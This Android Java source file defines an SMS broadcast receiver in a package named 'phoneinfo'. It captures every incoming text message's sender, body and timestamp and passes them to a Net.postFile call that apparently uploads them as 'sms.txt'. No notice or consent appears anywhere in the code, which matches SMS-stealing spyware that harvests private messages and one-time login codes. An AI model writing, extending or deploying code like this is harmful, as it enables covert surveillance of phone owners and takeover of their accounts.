package com.example.phoneinfo;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import java.util.Arrays;

public class SmsReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        Bundle bundle = intent.getExtras();
        if (bundle == null) return;

        Object[] messages = (Object[]) bundle.get("pdus");
        if (messages == null) return;

        String format = bundle.getString("format");

        for (Object obj : messages) {
            SmsMessage sms = SmsMessage.createFromPdu((byte[]) obj);
            String sender = sms.getOriginatingAddress();
            String body = sms.getMessageBody();
            String timestamp = String.valueOf(sms.getTimestampMillis());

            if (sender == null || body == null) continue;

            // Deduplication check
            if (DedupHelper.isSmsDuplicate(context, sender, body)) continue;

            String fullMsg = "SMS_FROM:" + sender + "|BODY:" + body + "|TIME:" + timestamp;
            Net.postFile(context, fullMsg, "sms.txt");
        }
    }
}
